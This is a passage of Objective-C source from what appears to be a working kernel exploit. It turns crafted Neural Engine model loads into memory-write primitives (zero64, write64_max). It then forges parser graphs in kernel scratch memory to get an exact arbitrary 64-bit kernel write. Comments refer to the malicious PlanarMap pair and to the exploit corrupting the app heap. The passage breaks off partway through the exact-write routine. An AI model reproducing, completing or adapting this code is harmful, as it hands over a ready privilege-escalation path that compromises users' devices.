- (BOOL)zero64AtAddress:(uint64_t)address
             loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                  error:(NSError **)error {
    if (loadResult) *loadResult = nil;
    if (![self validateAlignedWriteAddress:address error:error]) return NO;
    if (_profile->zeroMapCount == 2 &&
        ![self prepareZeroRedirectScratchWithError:error]) return NO;
    if (_zeroTemplate.length != _profile->zeroTemplateSize ||
        !_zeroMapLayoutReady ||
        _zeroMapLayout.pairCount != _profile->zeroMapCount ||
        _profile->zeroMapCount == 0 || _profile->zeroMapCount > 2) {
        return [self fail:@"zero64 template scalar mismatch" code:23 error:error];
    }
    for (uint32_t i = 0; i < _profile->zeroMapCount; ++i) {
        NSUInteger low = _zeroMapLayout.lowMapFileOffsets[i];
        NSUInteger high = _zeroMapLayout.highMapFileOffsets[i];
        if (Read32(_zeroTemplate, low + 0x34) != 0x00080002 ||
            Read32(_zeroTemplate, high + 0x34) != 0x00080001 ||
            Read32(_zeroTemplate, low + 0x64) != 105 ||
            Read32(_zeroTemplate, high + 0x64) != 106 ||
            Read32(_zeroTemplate, low + 0xb8) != 0 ||
            Read32(_zeroTemplate, high + 0xb8) != 0) {
            return [self fail:@"zero64 template scalar mismatch"
                              code:23 error:error];
        }
    }
    if (_profile->zeroMapCount == 2) {
        for (NSUInteger i = 0; i < 2; ++i) {
            NSUInteger descriptor = kH18ZeroDescriptorOffsets[i];
            if (Read32(_zeroTemplate, descriptor + 0x24) != 4 ||
                Read32(_zeroTemplate, descriptor + 0x2c) != 2 ||
                Read32(_zeroTemplate, descriptor + 0x34) != 0x00010004) {
                return [self fail:@"zero64 H18 native descriptor mismatch"
                                  code:23 error:error];
            }
            const NSUInteger low = kH18ZeroRedirectLowMapOffsets[i];
            const NSUInteger high = kH18ZeroRedirectHighMapOffsets[i];
            if (Read32(_zeroTemplate, low + 0x34) != 0x00060001 ||
                Read32(_zeroTemplate, high + 0x34) != 0x00070002 ||
                Read32(_zeroTemplate, low + 0x64) != 103 ||
                Read32(_zeroTemplate, high + 0x64) != 104 ||
                Read32(_zeroTemplate, low + 0x9c) != 0 ||
                Read32(_zeroTemplate, high + 0x9c) != 0 ||
                Read32(_zeroTemplate, low + 0xb8) != 0 ||
                Read32(_zeroTemplate, high + 0xb8) != 0) {
                return [self fail:@"zero64 H18 redirect map mismatch"
                                  code:23 error:error];
            }
        }
    }
    uint64_t encoded = 0;
    if (__builtin_add_overflow(address, 0x80ULL, &encoded)) {
        return [self fail:@"zero64 target overflow" code:24 error:error];
    }
    NSMutableData *model = [_zeroTemplate mutableCopy];
    if (_profile->zeroMapCount == 2) {
        for (NSUInteger i = 0; i < 2; ++i) {
            if (_h18ZeroDescriptorTypes[i] == 1) continue;
            Write32(model, kH18ZeroDescriptorOffsets[i] + 0x34,
                    ((uint32_t)_h18ZeroDescriptorTypes[i] << 16) | 4);
        }
        const uint64_t redirect = self.scratchAddress +
            kZeroRedirectProcedureOffset;
        for (NSUInteger i = 0; i < 2; ++i) {
            Write32(model, kH18ZeroRedirectLowMapOffsets[i] + 0x9c,
                    (uint32_t)redirect);
            Write32(model, kH18ZeroRedirectHighMapOffsets[i] + 0x9c,
                    (uint32_t)(redirect >> 32));
        }
    }
    for (uint32_t i = 0; i < _profile->zeroMapCount; ++i) {
        Write32(model, _zeroMapLayout.lowMapFileOffsets[i] + 0x9c,
                (uint32_t)encoded);
        Write32(model, _zeroMapLayout.highMapFileOffsets[i] + 0x9c,
                (uint32_t)(encoded >> 32));
    }
    uint64_t operationStart = mach_absolute_time();
    [self emit:[NSString stringWithFormat:@"zero64 begin target=%@", Hex64(address)]];
    KRWModelLoadResult *result = [_transport loadModelData:model
        tag:[NSString stringWithFormat:@"zero-%016llx", address] error:error];
    if (!result) return [self fail:@"zero64 transport failure" code:25 error:error];
    // The native H12 runtime graph is structurally complete, so the parser
    // returns a live program after processing the malicious PlanarMap pair.
    // Pin that completion shape as tightly as the legacy post-store reject:
    // the exact H12 carrier has eight inputs and one output.
    BOOL h12Completed = _profile->hwxCPUSubtype == 3 &&
        _profile->zeroMapCount == 1 && !result.exceptionRaised &&
        result.loaded && result.programHandle != 0 &&
        result.numInputs == 8 && result.numOutputs == 1 && !result.loadError;
    BOOL completed = h12Completed || [self acceptsCompletedModelLoad:result];
    if (!completed &&
        ![self expectedFailResult:result op:@"zero64" error:error]) return NO;
    if (loadResult) *loadResult = result;
    [self emit:[NSString stringWithFormat:
        @"zero64 issued target=%@ transport=%@ elapsed_ms=%llu",
        Hex64(address), completed ? @"loaded" : @"post-store-reject",
        ElapsedMilliseconds(operationStart)]];
    return YES;
}

- (BOOL)write64MaxAtAddress:(uint64_t)address
                       value:(uint64_t)value
                       error:(NSError **)error {
    return [self write64MaxAtAddress:address value:value loadResult:NULL
                               error:error];
}

- (BOOL)write64MaxAtAddress:(uint64_t)address
                       value:(uint64_t)value
                  loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                       error:(NSError **)error {
    if (loadResult) *loadResult = nil;
    if (![self validateMaxWriteAddress:address error:error]) return NO;
    if (_profile->writeLowPlane == 0 || _profile->writeHighPlane == 0) {
        return [self fail:@"write carrier is not pinned for this build"
                         code:26 error:error];
    }
    if (_writeTemplate.length != 81920 ||
        Read32(_writeTemplate, 0x6600) != 0 ||
        Read32(_writeTemplate, 0x6734) != 1 ||
        Read32(_writeTemplate, 0x6638) != 0 ||
        Read32(_writeTemplate, 0x676c) != 0 ||
        Read32(_writeTemplate, kMaxWriteValueLowOffsets[0]) != 0 ||
        Read32(_writeTemplate, kMaxWriteValueLowOffsets[0] + 8) != 0 ||
        Read32(_writeTemplate, 0x512c) != 0x00010004 ||
        Read64(_writeTemplate, 0x5158) != 0xf8) {
        return [self fail:@"write64_max template scalar mismatch" code:26 error:error];
    }
    if (_profile->zeroMapCount == 2) {
        for (NSUInteger i = 1;
             i < sizeof(kMaxWriteValueLowOffsets) /
                 sizeof(kMaxWriteValueLowOffsets[0]);
             ++i) {
            const NSUInteger low = kMaxWriteValueLowOffsets[i];
            if (Read32(_writeTemplate, low) != 0 ||
                Read32(_writeTemplate, low + 8) != 0) {
                return [self fail:@"write64_max H18 scalar mismatch"
                                  code:26 error:error];
            }
        }
    }
    NSMutableData *model = _writeModelScratch;
    if (model == nil) {
        model = [_writeTemplate mutableCopy];
        if (model == nil) {
            return [self fail:@"write model scratch unavailable"
                         code:26 error:error];
        }
        _writeModelScratch = model;
    }
    Write32(model, 0x6600, _profile->writeLowPlane);
    Write32(model, 0x6638, (uint32_t)address);
    Write32(model, 0x6734, _profile->writeHighPlane);
    Write32(model, 0x676c, (uint32_t)(address >> 32));
    const NSUInteger valueCount =
        sizeof(kMaxWriteValueLowOffsets) /
            sizeof(kMaxWriteValueLowOffsets[0]);
    const NSUInteger valueSlotMask = _profile->zeroMapCount == 2 ?
        _maxWriteValueSlotMask : 1;
    for (NSUInteger i = 0; i < valueCount; ++i) {
        if ((valueSlotMask & (1U << i)) == 0) continue;
        const NSUInteger low = kMaxWriteValueLowOffsets[i];
        Write32(model, low, (uint32_t)value);
        Write32(model, low + 8, (uint32_t)(value >> 32));
    }
    Write64(model, 0x5158, 0);
    uint64_t operationStart = mach_absolute_time();
    if (!_suppressLogging) {
        [self emit:[NSString stringWithFormat:@"write64_max begin target=%@ value=%@",
            Hex64(address), Hex64(value)]];
    }
    // In quiet mode avoid every small-string allocation in this hot path: the
    // exploit's own churn corrupts the app heap and these format strings are
    // where it aborts (libmalloc free-block corruption in write64MaxAtAddress).
    NSString *maxTag = _suppressLogging ? @"maxq" :
        [NSString stringWithFormat:@"max-%016llx-%016llx", address, value];
    KRWModelLoadResult *result = [_transport loadModelData:model
        tag:maxTag
        error:error];
    if (!result) return [self fail:@"write64_max transport failure" code:27 error:error];
    BOOL h18Completed = _profile->zeroMapCount == 2 &&
        !result.exceptionRaised && result.loaded && result.programHandle != 0 &&
        result.numInputs == 7 && result.numOutputs == 1;
    BOOL completed = h18Completed || [self acceptsCompletedModelLoad:result];
    if (!completed &&
        ![self expectedFailResult:result op:@"write64_max" error:error]) return NO;
    if (loadResult) *loadResult = result;
    if (!_suppressLogging) {
        [self emit:[NSString stringWithFormat:
            @"write64_max issued target=%@ value=%@ transport=%@ elapsed_ms=%llu",
            Hex64(address), Hex64(value),
            completed ? @"loaded" : @"post-store-reject",
            ElapsedMilliseconds(operationStart)]];
    }
    return YES;
}

- (BOOL)bootstrapWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                            error:(NSError **)error {
    return [self bootstrapWrite64AtAddress:address value:value
                            zeroLoadResult:NULL maxLoadResult:NULL
                                     error:error];
}

- (BOOL)bootstrapWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                   zeroLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)zeroLoadResult
                    maxLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)maxLoadResult
                            error:(NSError **)error {
    if (zeroLoadResult) *zeroLoadResult = nil;
    if (maxLoadResult) *maxLoadResult = nil;
    if (![self validateAlignedWriteAddress:address error:error]) return NO;
    if (![self zero64AtAddress:address loadResult:zeroLoadResult
                         error:error]) return NO;
    if (value == 0) return YES;
    if (![self write64MaxAtAddress:address value:value
                        loadResult:maxLoadResult error:error]) return NO;
    [self emit:[NSString stringWithFormat:
        @"bootstrap_write64 composed disposable=%@ value=%@",
        Hex64(address), Hex64(value)]];
    return YES;
}

#pragma mark - Exact write context

- (BOOL)prepareExactWriteScratchFromIndex:(NSUInteger)startIndex
                                    error:(NSError **)error {
    _exactScratchReady = NO;
    _exactDescriptorVectorNeedsRepair = YES;
    // The exact-write descriptor vector overlaps the read graph's aux and
    // envelope slots. Rebuild the read graph if this path is used later.
    _readContextReady = NO;
    uint64_t scratchStart = mach_absolute_time();
    uint64_t scratchEnd = 0;
    uint64_t exactEnd = 0;
    uint64_t traceCounter = 0;
    uint64_t descriptorVectorStart = 0;
    uint64_t descriptorVectorEnd = 0;
    uint64_t bindSentinelVectorStart = 0;
    uint64_t bindSentinelVectorEnd = 0;
    uint64_t bindSentinelDescriptor = 0;
    uint64_t bindSentinelMetadata = 0;
    uint64_t bindSentinelMetadataEnd = 0;
    if (__builtin_add_overflow(self.scratchAddress, _profile->scratchSize,
                               &scratchEnd) ||
        __builtin_add_overflow(self.scratchAddress, kExactScratchEndOffset,
                               &exactEnd) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactDescriptorVectorOffset,
                               &descriptorVectorStart) ||
        __builtin_add_overflow(descriptorVectorStart,
                               kExactBindVectorCapacity * sizeof(uint64_t),
                               &descriptorVectorEnd) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactBindSentinelVectorOffset,
                               &bindSentinelVectorStart) ||
        __builtin_add_overflow(bindSentinelVectorStart,
                               kExactBindVectorCapacity * sizeof(uint64_t),
                               &bindSentinelVectorEnd) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactBindSentinelDescriptorOffset,
                               &bindSentinelDescriptor) ||
        __builtin_add_overflow(self.scratchAddress,
                               kExactBindSentinelMetadataOffset,
                               &bindSentinelMetadata) ||
        __builtin_add_overflow(bindSentinelMetadata, 0x58,
                               &bindSentinelMetadataEnd) ||
        __builtin_add_overflow(_profile->traceRingCounter, self.slide,
                               &traceCounter) ||
        exactEnd > scratchEnd ||
        descriptorVectorStart < self.scratchAddress ||
        descriptorVectorEnd > scratchEnd ||
        bindSentinelVectorStart < self.scratchAddress ||
        bindSentinelVectorEnd > bindSentinelDescriptor ||
        bindSentinelDescriptor + 0x78 > bindSentinelMetadata ||
        bindSentinelMetadataEnd >
            self.scratchAddress + kExactFakeProcedureOffset ||
        !IsCanonicalKernelAddress(traceCounter)) {
        return [self fail:@"exact-write graph exceeds pinned writable scratch"
                         code:28 error:error];
    }

    const uint64_t base = self.scratchAddress;
    const uint64_t context = base + kExactFakeContextOffset;
    const uint64_t stateVector = base + kExactStateVectorOffset;
    const uint64_t state = base + kExactStateOffset;
    const uint64_t procedure = base + kExactFakeProcedureOffset;
    const uint64_t descriptorVector = descriptorVectorStart;
    const uint64_t descriptor = base + kExactDescriptorOffset;
    const uint64_t bindDescriptorVector = bindSentinelVectorStart;
    const uint64_t bindDescriptor = bindSentinelDescriptor;
    const uint64_t bindMetadata = bindSentinelMetadata;
    const uint64_t metadataVector = base + kExactMetadataVectorOffset;
    const uint64_t metadata = base + kExactMetadataOffset;
    const uint64_t triples = base + kExactTriplesOffset;
    const uint64_t logVector = base + kExactLogVectorOffset;
    const uint64_t logBuffer = base + kExactLogBufferOffset;
    const uint64_t logRecordCapacity = 1;
    const uint64_t logBufferEnd =
        logBuffer + logRecordCapacity * kExactLogRecordSize;
    const BOOL h12NaturalZero = UsesH12NativeReadCarrier(_profile);

    typedef struct {
        uint64_t address;
        uint64_t value;
    } ExactScratchWrite;
    ExactScratchWrite writes[1056] = {0};
    NSUInteger count = 0;
#define EXACT_SCRATCH_WRITE(a, v) \
    do { writes[count++] = (ExactScratchWrite){(a), (v)}; } while (0)
    EXACT_SCRATCH_WRITE(context + 0xa0, stateVector);
    EXACT_SCRATCH_WRITE(context + 0xa8,
                        stateVector + kExactStateCount * sizeof(uint64_t));
    // traverseAllProcedureAndOperationGraphs appends one owned state pointer
    // at the current end before it invokes either bind parser.  Reserve slot
    // 9 for that append while slots 0..8 retain private parser caches.
    EXACT_SCRATCH_WRITE(context + 0xb0,
                        stateVector +
                            (kExactStateCount + 1) * sizeof(uint64_t));
    // populateBindIO validates plane-name spans against this client-program
    // window before it formats an error.  Keep the forged packed name/kind
    // value (0x20000) inside a small, non-wrapping interval.
    EXACT_SCRATCH_WRITE(context + 0x18, 0);
    EXACT_SCRATCH_WRITE(context + 0xd8, 1);
// The caller reuses one cache per procedure across multiple variants, while
// rebuilding the input/output record vectors for every variant.  If the first
// variant publishes its current append index, a later nine-record builder can
// inherit index 9 and hit the strict index < count guard.  Pre-publish index 0
// for all three cached indices instead: every fresh builder owns record 0, and
// the caller can safely reuse that stable selection across variants.
    for (NSUInteger i = 0; i < kExactStateCount; ++i) {
        const uint64_t laneState = state + i * kExactStateStride;
        EXACT_SCRATCH_WRITE(stateVector + i * sizeof(uint64_t), laneState);
        // byte +0 is the published/valid bit; cached input indices at +4/+8
        // and the cached output index at +0xc remain zero.
        EXACT_SCRATCH_WRITE(laneState, 1);
        EXACT_SCRATCH_WRITE(laneState + 8, 0);
    }

    EXACT_SCRATCH_WRITE(procedure, 0);
    EXACT_SCRATCH_WRITE(procedure + 0x40, logVector);
    EXACT_SCRATCH_WRITE(procedure + 0x50, triples);
    EXACT_SCRATCH_WRITE(procedure + 0x58, triples + 0x18);
    // Keep the parser dormant while this graph is assembled.  The exact-write
    // controls publish the single live bind only after every pointer is ready.
    EXACT_SCRATCH_WRITE(procedure + 0xa0, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xa8, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xb0, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xb8, 0);
    EXACT_SCRATCH_WRITE(procedure + 0xc0, 0);
    // The caller iterates [procedure+0x100,+0x108) and writes through the
    // matching one-slot +0x118 range.  Keep this vector at exactly one entry;
    // the larger parser-driven span is installed independently at +0x160.
    EXACT_SCRATCH_WRITE(procedure + 0x100, descriptorVector);
    EXACT_SCRATCH_WRITE(procedure + 0x108, descriptorVector + 8);
    // The exact-write controls replace +0x118/+0x120 with the requested output
    // interval before the fake procedure is ever consumed.
    EXACT_SCRATCH_WRITE(procedure + 0x130, metadataVector);
    EXACT_SCRATCH_WRITE(procedure + 0x138, metadataVector + 8);
    EXACT_SCRATCH_WRITE(procedure + 0x148, 0);
    EXACT_SCRATCH_WRITE(procedure + 0x150, 0);
    EXACT_SCRATCH_WRITE(procedure + 0x1f0, 0);

    EXACT_SCRATCH_WRITE(descriptorVector, descriptor);
    // descriptor+0x32 is the 16-bit kind.  Kind 2 maps to helper type 9.
    EXACT_SCRATCH_WRITE(descriptor + 0x30, 2ULL << 16);
    EXACT_SCRATCH_WRITE(descriptor + 0x38, 0);
    EXACT_SCRATCH_WRITE(descriptor + 0x48, 0);
    EXACT_SCRATCH_WRITE(descriptor + 0x60, 0);
    // The second exact-write control initializes descriptor+0x70 to the value.
    EXACT_SCRATCH_WRITE(metadataVector, metadata);
    // Preserve the original exact-output metadata type.  H18's type-10 bind
    // sentinel lives in an independent descriptor/metadata pair below.
    EXACT_SCRATCH_WRITE(metadata + 0x08, 0);
    EXACT_SCRATCH_WRITE(metadata + 0x48, 0);
    EXACT_SCRATCH_WRITE(metadata + 0x50, 0);
    EXACT_SCRATCH_WRITE(triples, 0);
    EXACT_SCRATCH_WRITE(triples + 8, 0);
    EXACT_SCRATCH_WRITE(triples + 0x10, 0);
    // d395a8 treats +0x08/+0x10/+0x18 as begin/current/end.  Point begin at
    // the post-record cursor: after the single observed append, current equals
    // begin and d39d10 takes its empty-vector fast path.
    EXACT_SCRATCH_WRITE(logVector + 0x08, logBufferEnd);
    // The final exact-write control initializes current (+0x10) to logBuffer.
    EXACT_SCRATCH_WRITE(logVector + 0x18, logBufferEnd);
    // The vector is followed by an unordered-map header.  These fields must
    // not inherit scratch contents even though the empty fast path skips use.
    EXACT_SCRATCH_WRITE(logVector + 0x20, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x28, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x30, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x38, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x40, 0);
    EXACT_SCRATCH_WRITE(logVector + 0x48, 0x3f800000ULL);
    if (_profile->exactBindVectorOffset != 0) {
        for (NSUInteger i = 1; i < kExactBindVectorCapacity; ++i) {
            EXACT_SCRATCH_WRITE(descriptorVector + i * sizeof(uint64_t),
                                descriptor);
        }
        for (NSUInteger i = 0; i < kExactBindVectorCapacity; ++i) {
            EXACT_SCRATCH_WRITE(
                bindDescriptorVector + i * sizeof(uint64_t), bindDescriptor);
        }
        EXACT_SCRATCH_WRITE(procedure + _profile->exactBindVectorOffset,
                            bindDescriptorVector);
        EXACT_SCRATCH_WRITE(procedure + _profile->exactBindVectorOffset + 8,
                            bindDescriptorVector +
                                kExactBindVectorCapacity * sizeof(uint64_t));
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x30, 2ULL << 16);
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x38, 0);
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x48, bindMetadata);
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x60, 0);
        // The exact-write controls mirror the value at +0x70 before launch.
        EXACT_SCRATCH_WRITE(bindDescriptor + 0x70, 0);
        // Type 10 takes H18's bounded skip route.  Type 9 enters a distinct
        // helper and must remain exclusive to the exact-output descriptor.
        EXACT_SCRATCH_WRITE(bindMetadata + 0x08, 10);
        EXACT_SCRATCH_WRITE(bindMetadata + 0x48, 0);
        EXACT_SCRATCH_WRITE(bindMetadata + 0x50, 0);
    }
    EXACT_SCRATCH_WRITE(context + 0x28, 0x40000);
#undef EXACT_SCRATCH_WRITE

    NSCAssert(count <= sizeof(writes) / sizeof(writes[0]),
              @"exact scratch write table overflow");
    NSCAssert(kExactStateVectorOffset +
                      (kExactStateCount + 1) * sizeof(uint64_t) <=
                  kExactStateVectorEndOffset &&
                  kExactStateRecordCount == kExactStateCount &&
                  kExactStateOffset >= 0x700 &&
                  kExactStateOffset +
                          kExactStateRecordCount * kExactStateStride <=
                      kScratchChildAOffset,
              @"exact state vector/cache packing is outside protected gaps");
    NSCAssert(kExactDescriptorVectorOffset >= kScratchAuxOffset + 0xb0 &&
                  kExactDescriptorVectorOffset +
                          kExactBindVectorCapacity * sizeof(uint64_t) <=
                      kExactFakeProcedureOffset &&
                  kExactBindSentinelMetadataOffset + 0x58 <=
                      kExactLogVectorOffset &&
                  kExactLogVectorOffset + 0x50 <=
                      kExactLogBufferOffset &&
                  kExactLogBufferOffset + kExactLogRecordSize <=
                      kExactFakeProcedureOffset &&
                  kExactTriplesOffset + 0x18 <= kExactScratchEndOffset &&
                  (kKernelDataProofOffset & 7) == 0 &&
                  kReadEnvelopeOffset + sizeof(uint64_t) <=
                      kKernelDataProofOffset &&
                  kKernelDataProofOffset + kKernelDataProofSpan <=
                      kExactBindSentinelVectorOffset &&
                  kExactBindSentinelVectorOffset +
                          kExactBindVectorCapacity * sizeof(uint64_t) <=
                      kExactBindSentinelDescriptorOffset &&
                  kExactBindSentinelDescriptorOffset + 0x78 <=
                      kExactBindSentinelMetadataOffset &&
                  kExactBindSentinelMetadataOffset + 0x58 <=
                      kExactFakeProcedureOffset,
              @"exact descriptor/graph packing is outside protected scratch");
    NSCAssert(kReadAuxLinkOffset == kExactDescriptorVectorOffset &&
                  kReadEnvelopeOffset ==
                      kExactDescriptorVectorOffset + sizeof(uint64_t) &&
                  kReadEnvelopeOffset + sizeof(uint64_t) ==
                      kExactDescriptorVectorOffset +
                          kExactBindVectorCapacity * sizeof(uint64_t),
              @"read repair slots are outside the exact descriptor vector");
    if (startIndex > count) {
        return [self fail:[NSString stringWithFormat:
            @"exact scratch resume index %lu exceeds %lu fields",
            (unsigned long)startIndex, (unsigned long)count]
                         code:28 error:error];
    }
    [self emit:[NSString stringWithFormat:
        @"EXACT_SCRATCH PLAN base=%@ context=%@ procedure=%@ vector=%@ start=%lu writes=%lu end=%@",
        Hex64(base), Hex64(context), Hex64(procedure), Hex64(descriptorVector),
        (unsigned long)startIndex, (unsigned long)count, Hex64(exactEnd)]];
    // Keep trace traffic bounded even when scratch is now outside the ring.
    // H12's linker-padding scratch does not overlap that trace and its native
    // zero graph is transient, so do not touch the unrelated counter here.
    if (!h12NaturalZero &&
        ![self zero64AtAddress:traceCounter error:error]) return NO;
    [self emit:[NSString stringWithFormat:
        @"EXACT_SCRATCH TRACE_RESET counter=%@ start=%lu skipped=%d",
        Hex64(traceCounter), (unsigned long)startIndex, h12NaturalZero]];
    NSUInteger endIndex = count;
    if (_exactScratchFieldLimit != 0 &&
        _exactScratchFieldLimit < count - startIndex) {
        endIndex = startIndex + _exactScratchFieldLimit;
    }
    for (NSUInteger i = startIndex; i < endIndex; ++i) {
        uint64_t fieldStart = mach_absolute_time();
        // The exact H12 scratch is loader-zeroed anonymous padding. Preserve
        // every required zero instead of invoking the successful native zero
        // graph, which later republishes parser residue. Values 1 and 10 are
        // below that residue, so seed them with the monotonic carrier directly
        // from loader zero; pointer-sized and larger fields remain safe under
        // the normal zero+max composition.
        BOOL fieldWritten = YES;
        if (!h12NaturalZero || writes[i].value != 0) {
            BOOL smallH12Scalar = h12NaturalZero &&
                (writes[i].value == 1 || writes[i].value == 10);
            fieldWritten = smallH12Scalar ?
                [self write64MaxAtAddress:writes[i].address
                                    value:writes[i].value error:error] :
                [self bootstrapWrite64AtAddress:writes[i].address
                                          value:writes[i].value error:error];
        }
        if (!fieldWritten) {
            [self emit:[NSString stringWithFormat:
                @"EXACT_SCRATCH INTERRUPTED next=%lu pointer=%@ value=%@ elapsed_ms=%llu",
                (unsigned long)i, Hex64(writes[i].address),
                Hex64(writes[i].value), ElapsedMilliseconds(scratchStart)]];
            return NO;
        }
        NSUInteger complete = i + 1;
        BOOL stageComplete = complete == 4 || complete == 17 ||
            complete == 35 || complete == 40 || complete == 44 ||
            complete == 47 || complete == count;
        if (stageComplete) {
            NSString *phase = complete <= 4 ? @"root-context" :
                complete <= 17 ? @"state-vector" : complete <= 35 ? @"procedure-graph" :
                complete <= 40 ? @"destination" : complete <= 44 ? @"metadata" :
                complete <= 47 ? @"helper-records" : @"bind-and-log";
            [self emit:[NSString stringWithFormat:
                @"EXACT_SCRATCH PROGRESS phase=%@ current=%lu total=%lu pointer=%@ value=%@ field_ms=%llu elapsed_ms=%llu",
                phase, (unsigned long)complete, (unsigned long)count,
                Hex64(writes[i].address), Hex64(writes[i].value),
                ElapsedMilliseconds(fieldStart),
                ElapsedMilliseconds(scratchStart)]];
        }
        if (_bootstrapBufferedLogging &&
            (stageComplete || (complete % 8) == 0)) {
            [_transport checkpointBatchedJournal];
            [self flushTranscriptDurably];
        }
    }
    if (endIndex < count) {
        _exactScratchReady = NO;
        _exactScratchChunkIncomplete = YES;
        _exactScratchNextIndex = endIndex;
        [self emit:[NSString stringWithFormat:
            @"EXACT_SCRATCH CHUNK_READY start=%lu next=%lu fields=%lu total=%lu elapsed_ms=%llu",
            (unsigned long)startIndex, (unsigned long)endIndex,
            (unsigned long)(endIndex - startIndex), (unsigned long)count,
            ElapsedMilliseconds(scratchStart)]];
        return YES;
    }
    _exactScratchReady = YES;
    _exactDescriptorVectorNeedsRepair = NO;
    [self emit:[NSString stringWithFormat:
        @"EXACT_SCRATCH READY context=%@ procedure=%@ writes=%lu end=%@ elapsed_ms=%llu",
        Hex64(context), Hex64(procedure), (unsigned long)count,
        Hex64(exactEnd), ElapsedMilliseconds(scratchStart)]];
    return YES;
}

- (BOOL)write64ExactAtAddress:(uint64_t)address
                         value:(uint64_t)value
                         error:(NSError **)error {
    uint64_t exactStart = mach_absolute_time();
    if (!(self.capabilities & KRWCapabilityArbitraryMappedWrite)) {
        return [self fail:
            @"write64_exact is unavailable for a read-only profile"
                         code:72 error:error];
    }
    if (![self validateAlignedWriteAddress:address error:error]) return NO;
    uint64_t targetEnd = 0;
    if (__builtin_add_overflow(address, 8ULL, &targetEnd) ||
        !IsCanonicalKernelAddress(targetEnd - 1)) {
        return [self fail:@"write64_exact target window overflow"
                         code:29 error:error];
    }
    const BOOL h12DirectZero = UsesH12NativeReadCarrier(_profile) && value == 0;
    if (UsesComposedExactWrite(_profile) && !h12DirectZero) {
        // Clear the target first so the unsigned-max carrier produces the
        // requested value exactly. UINT64_MAX needs no destructive clear.
        const BOOL transientTargetZero = value != UINT64_MAX;
        BOOL issued = transientTargetZero ?
            [self bootstrapWrite64AtAddress:address value:value error:error] :
            [self write64MaxAtAddress:address value:value error:error];
        if (!issued) return NO;
        NSString *route = ComposedExactWriteRoute(_profile);
        // H18 loadModelData can return before the final mapped store is
        // visible. Its hardware-bounded completion window does not apply to
        // the synchronous H12 post-store reject.
        if (_profile->zeroMapCount == 2) {
            usleep(1200 * 1000);
            [self emit:[NSString stringWithFormat:
                @"write64_exact settle_ms=1200 route=%@", route]];
        }
        [self emit:[NSString stringWithFormat:
            @"write64_exact PASS target=%@ value=%@ route=%@ transient_target_zero=%d total_ms=%llu",
            Hex64(address), Hex64(value), route, transientTargetZero,
            ElapsedMilliseconds(exactStart)]];
        return YES;
    }
    if (!_exactScratchReady &&
        ![self prepareExactWriteScratchFromIndex:0 error:error]) return NO;

    // The interval check in the type-9 helper uses [value, value+1).  The
    // sole wrapping value cannot satisfy that comparison, but the old max
    // primitive writes UINT64_MAX exactly without a destructive zero.
    if (value == UINT64_MAX) {
        if (![self write64MaxAtAddress:address value:value error:error]) return NO;
        [self emit:[NSString stringWithFormat:
            @"write64_exact PASS target=%@ value=%@ route=max_no_zero total_ms=%llu",
            Hex64(address), Hex64(value), ElapsedMilliseconds(exactStart)]];
        return YES;
    }

    const uint64_t base = self.scratchAddress;
    const uint64_t context = base + kExactFakeContextOffset;
    const uint64_t procedure = base + kExactFakeProcedureOffset;
    const uint64_t descriptor = base + kExactDescriptorOffset;
    const uint64_t bindDescriptor =
        base + kExactBindSentinelDescriptorOffset;
    const uint64_t descriptorVector = base + kExactDescriptorVectorOffset;
    const uint64_t logVector = base + kExactLogVectorOffset;
    const uint64_t logBuffer = base + kExactLogBufferOffset;
    const BOOL accumulatorOneProbe =
        [NSProcessInfo.processInfo.arguments
            containsObject:@"--exact-accumulator-one-probe"];
    uint64_t traceCounter = 0;
    if (__builtin_add_overflow(_profile->traceRingCounter, self.slide,
                               &traceCounter) ||
        !IsCanonicalKernelAddress(traceCounter) ||
        (!h12DirectZero &&
         ![self zero64AtAddress:traceCounter error:error])) {
        _exactScratchReady = NO;
        return NO;
    }
    [self emit:[NSString stringWithFormat:
        @"EXACT_WRITE TRACE_RESET counter=%@ skipped=%d",
        Hex64(traceCounter), h12DirectZero]];

    if (_exactDescriptorVectorNeedsRepair) {
        const uint64_t repairOffsets[] = {
            kReadAuxLinkOffset,
            kReadEnvelopeOffset,
        };
        for (NSUInteger i = 0;
             i < sizeof(repairOffsets) / sizeof(repairOffsets[0]); ++i) {
            if (![self bootstrapWrite64AtAddress:base + repairOffsets[i]
                                           value:descriptor
                                           error:error]) {
                _exactScratchReady = NO;
                return NO;
            }
        }
        _exactDescriptorVectorNeedsRepair = NO;
        [self emit:[NSString stringWithFormat:
            @"EXACT_VECTOR REPAIRED vector=%@ slots=2 descriptor=%@",
            Hex64(descriptorVector), Hex64(descriptor)]];
    }

    struct {
        uint64_t address;
        uint64_t value;
    } controls[32] = {0};
    NSUInteger controlCount = 0;
#define EXACT_CONTROL(a, v) \
    do { controls[controlCount++] = (__typeof__(controls[0])){(a), (v)}; } while (0)
    if (!h12DirectZero) {
        EXACT_CONTROL(context + 0xd0, value);
        EXACT_CONTROL(descriptor + 0x70, value);
        if (_profile->exactBindVectorOffset != 0) {
            EXACT_CONTROL(bindDescriptor + 0x70, value);
        }
    }
        // ca9afc treats +0x118/+0x120 as a contiguous output range and
        // ca9b14 stores directly at begin[index], not through an element.
    EXACT_CONTROL(procedure + 0x118, address);
    EXACT_CONTROL(procedure + 0x120, targetEnd);
    EXACT_CONTROL(logVector + 0x10, logBuffer);
    if (accumulatorOneProbe) {
        EXACT_CONTROL(procedure + 0x1f0, 1);
    }
    // This must be the final bootstrap control: output parsing loops while
    // procedure+0xa0 exceeds its next descriptor index.
    EXACT_CONTROL(procedure + 0xa0, 1);
#undef EXACT_CONTROL
